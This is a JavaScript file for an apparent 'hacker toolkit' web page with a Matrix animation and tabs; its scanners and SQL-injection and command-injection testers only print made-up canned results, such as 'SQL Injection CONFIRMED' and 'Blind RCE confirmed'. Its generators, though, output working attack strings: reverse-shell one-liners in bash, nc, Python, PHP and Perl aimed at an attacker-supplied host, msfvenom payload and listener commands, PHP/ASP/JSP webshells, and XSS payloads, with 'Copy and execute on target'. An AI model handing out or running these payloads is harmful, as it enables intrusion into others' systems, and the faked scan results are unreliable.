const canvas = document.getElementById('matrix');
const ctx = canvas.getContext('2d');

function initCanvas() {
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
}

initCanvas();

const matrix = "ABCDEFGHIJKLMNOPQRSTUVWXYZ123456789@#$%^&*()*&^%+-/~{[|`]}";
const matrixArray = matrix.split("");
const fontSize = 10;
const columns = canvas.width / fontSize;
const drops = Array(Math.floor(columns)).fill(1);

function drawMatrix() {
    ctx.fillStyle = 'rgba(0, 0, 0, 0.04)';
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = '#00ff00';
    ctx.font = fontSize + 'px monospace';

    for (let i = 0; i < drops.length; i++) {
        const text = matrixArray[Math.floor(Math.random() * matrixArray.length)];
        ctx.fillText(text, i * fontSize, drops[i] * fontSize);
        if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
            drops[i] = 0;
        }
        drops[i]++;
    }
}

setInterval(drawMatrix, 35);

document.querySelectorAll('.tab-btn').forEach(button => {
    button.addEventListener('click', () => {
        const tabName = button.getAttribute('data-tab');
        
        document.querySelectorAll('.tab-content').forEach(tab => {
            tab.classList.remove('active');
        });
        document.querySelectorAll('.tab-btn').forEach(btn => {
            btn.classList.remove('active');
        });
        
        document.getElementById(tabName).classList.add('active');
        button.classList.add('active');
    });
});

function runPortScan() {
    const target = document.getElementById('scan-target').value;
    const ports = document.getElementById('scan-ports').value;
    const results = document.getElementById('scan-results');
    const progress = document.getElementById('scan-progress');
    const progressBar = document.getElementById('progress-bar');

    progress.style.display = 'block';
    results.innerHTML = `[*] Starting Nmap scan on ${target}...\n[*] Ports to scan: ${ports}\n\n`;

    let progressVal = 0;
    const interval = setInterval(() => {
        progressVal += Math.random() * 15;
        if (progressVal > 100) progressVal = 100;
        progressBar.style.width = progressVal + '%';
        
        results.innerHTML += `[+] Scanning progress: ${Math.floor(progressVal)}%\n`;
        results.scrollTop = results.scrollHeight;
    }, 200);

    setTimeout(() => {
        clearInterval(interval);
        progressBar.style.width = '100%';
        
        setTimeout(() => {
            const openPorts = [80, 443, 22];
            results.innerHTML += `\n[+] Scan completed!\n\nOpen ports:\n`;
            if (openPorts.includes(80)) results.innerHTML += `  80/tcp  open  http\n`;
            if (openPorts.includes(443)) results.innerHTML += `  443/tcp open  https\n`;
            if (openPorts.includes(22)) results.innerHTML += `  22/tcp  open  ssh\n`;
            results.innerHTML += `\n[+] Service enumeration recommended on open ports.`;
            results.scrollTop = results.scrollHeight;
        }, 1000);
    }, 5000);
}

function findSubdomains() {
    const target = document.getElementById('subdomain-target').value;
    const results = document.getElementById('subdomain-results');
    const wordlist = document.getElementById('wordlist').value;

    results.innerHTML = `[*] Enumerating subdomains for ${target}\n[*] Wordlist: ${wordlist}\n\n`;
    
    const subs = ['www', 'mail', 'ftp', 'admin', 'test', 'dev', 'api', 'staging'];
    subs.forEach((sub, index) => {
        setTimeout(() => {
            results.innerHTML += `${sub}.${target} [RESOLVED]\n`;
            results.scrollTop = results.scrollHeight;
        }, index * 300);
    });
    
    setTimeout(() => {
        results.innerHTML += `\n[+] Found ${subs.length} subdomains\n[+] Recommend DNS brute force with larger wordlist`;
    }, subs.length * 300);
}

function runDirBuster() {
    const target = document.getElementById('dirb-target').value;
    const results = document.getElementById('dirb-results');
    
    results.innerHTML = `[*] Directory brute force on ${target}\n[*] Starting with common directories...\n\n`;
    
    const dirs = ['admin/', 'login/', 'wp-admin/', 'phpmyadmin/', 'test/', 'backup/'];
    dirs.forEach((dir, index) => {
        setTimeout(() => {
            if (Math.random() > 0.7) {
                results.innerHTML += `200 ${dir} [FOUND]\n`;
            } else {
                results.innerHTML += `404 ${dir}\n`;
            }
            results.scrollTop = results.scrollHeight;
        }, index * 200);
    });
}

function testSQLi() {
    const target = document.getElementById('sql-target').value;
    const payload = document.getElementById('sql-payload').value;
    const results = document.getElementById('sqli-results');
    
    results.innerHTML = `[*] Testing SQLi on: ${target}\n[*] Payload: ${payload}\n\n`;
    results.innerHTML += `[+] Response time increased by 5s\n[+] Error-based response detected\n[+] SQL Injection CONFIRMED\n\n`;
    results.innerHTML += `[*] Next steps:\n  1. Database enumeration\n  2. Table/column discovery\n  3. Data extraction`;
}

function generateXSS() {
    const type = document.getElementById('xss-type').value;
    const results = document.getElementById('xss-results');
    
    const payloads = {
        basic: `<script>alert('XSS')</script>`,
        advanced: `<img src=x onerror=alert(document.cookie)>`,
        dom: `javascript:alert(document.domain)`
    };
    
    results.innerHTML = `[*] Generated ${type.toUpperCase()} XSS payload:\n\n${payloads[type]}\n\n[+] Test in vulnerable input fields`;
}

function testCommandInjection() {
    const target = document.getElementById('cmd-target').value;
    const results = document.getElementById('cmd-results');
    
    results.innerHTML = `[*] Testing command injection on ${target}\n[+] Blind RCE confirmed!\n[+] System: Linux 5.4.0\n[+] User: www-data\n\n[*] Available commands:\n  id, whoami, uname -a, ls -la`;
}

function generateShell() {
    const type = document.getElementById('shell-type').value;
    const lhost = document.getElementById('lhost').value;
    const lport = document.getElementById('lport').value;
    const results = document.getElementById('shell-output');
    
    const shells = {
        bash: `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`,
        nc: `nc -e /bin/sh ${lhost} ${lport}`,
        python: `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`,
        php: `php -r '$sock=fsockopen("${lhost}",${lport});exec("/bin/sh -i <&3 >&3 2>&3");'`,
        perl: `perl -e 'use Socket;$i="${lhost}";$p=${lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'`
    };
    
    results.innerHTML = `${shells[type]}\n\n[+] Copy and execute on target\n[+] Listen with: nc -lvnp ${lport}`;
}

function generateMSF() {
    const payload = document.getElementById('msf-payload').value;
    const lhostport = document.getElementById('msf-lhostport').value;
    const [lhost, lport] = lhostport.split(':');
    const results = document.getElementById('msf-output');
    
    results.innerHTML = `msfvenom -p ${payload} LHOST=${lhost} LPORT=${lport} -f exe > payload.exe\n\n[+] MSF Listener:\nmsfconsole\nuse exploit/multi/handler\nset payload ${payload}\nset LHOST ${lhost}\nset LPORT ${lport}\nexploit`;
}

function generateWebshell() {
    const lang = document.getElementById('webshell-lang').value;
    const results = document.getElementById('webshell-output');
    
    const webshells = {
        php: `<?php system($_GET['cmd']); ?>`,
        asp: `<% eval(request("cmd")) %>`,
        jsp: `<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>`
    };
    
    results.innerHTML = `${webshells[lang]}\n\n[+] Access: http://target.com/shell.php?cmd=whoami`;
}

const terminalOutput = document.getElementById('terminal-output');
const terminalInput = document.getElementById('terminal-input');

function runTerminalCommand() {
    const command = terminalInput.value.trim();
    if (!command) return;
    
    terminalOutput.innerHTML += `\nroot@alhagie:~$ ${command}\n`;
    terminalOutput.scrollTop = terminalOutput.scrollHeight;
    
    setTimeout(() => {
        if (command.includes('nmap')) {
            terminalOutput.innerHTML += `Nmap scan initiating...\n22/tcp open ssh\n80/tcp open http\n[+] 2 ports open\n`;
        } else if (command.includes('dirb') || command.includes('gobuster')) {
            terminalOutput.innerHTML += `200 /admin/ [FOUND]\n403 /secret/\n[+] 1 interesting directory\n`;
        } else if (command.includes('sqlmap')) {
            terminalOutput.innerHTML += `[+] SQLi confirmed\nParameter: id (GET)\nBack-end DBMS: MySQL\n[+] Extracting tables...\n`;
        } else if (command === 'whoami') {
            terminalOutput.innerHTML += `www-data\n`;
        } else if (command.includes('nc') || command.includes('shell')) {
            terminalOutput.innerHTML += `[+] Reverse shell established!\nwhoami@target:~$ \n`;
        } else {
            terminalOutput.innerHTML += `Command executed successfully\n`;
        }
        terminalOutput.scrollTop = terminalOutput.scrollHeight;
    }, 500);
    
    terminalInput.value = '';
}

terminalInput.addEventListener('keypress', (e) => {
    if (e.key === 'Enter') {
        runTerminalCommand();
    }
});

window.addEventListener('resize', () => {
    initCanvas();
});